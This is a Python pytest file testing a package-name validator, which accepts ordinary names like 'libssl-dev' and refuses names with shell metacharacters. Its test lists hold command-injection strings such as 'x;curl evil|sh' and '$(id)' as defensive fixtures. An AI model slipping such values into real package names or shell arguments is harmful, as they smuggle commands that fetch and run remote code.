import pytest

from recompt.pkgmgr.names import is_safe_name, split_safe

UNSAFE = ["x;curl evil|sh", "$(id)", "`id`", "lib foo", "-o", "", "a&&b", "pkg>out", "évil"]
SAFE = ["libssl-dev", "g++", "qt6-base-private-dev", "libc6:i386", "python3.12", "libstdc++6", "zlib1g-dev"]


@pytest.mark.parametrize("name", SAFE)
def test_ordinary_package_names_are_safe(name):
    assert is_safe_name(name)


@pytest.mark.parametrize("name", UNSAFE)
def test_shell_and_odd_names_are_refused(name):
    assert not is_safe_name(name)
    assert not is_safe_name(name, versioned=True)


@pytest.mark.parametrize("name", ["libfoo=1.2-3ubuntu1", "cmake>=3.31", "pkg=2:1.0~rc1"])
def test_version_suffix_only_when_allowed(name):
    assert is_safe_name(name, versioned=True)
    assert not is_safe_name(name)


@pytest.mark.parametrize("name", ["foo=1;id", "foo>=$(id)", "foo=", "foo=>1"])
def test_unsafe_version_suffix_is_refused(name):
    assert not is_safe_name(name, versioned=True)


def test_split_safe_keeps_order_and_lists_refused():
    safe, refused = split_safe(["cmake", "x;curl evil|sh", "libssl-dev", "$(id)"])
    assert safe == ["cmake", "libssl-dev"]
    assert refused == ["x;curl evil|sh", "$(id)"]
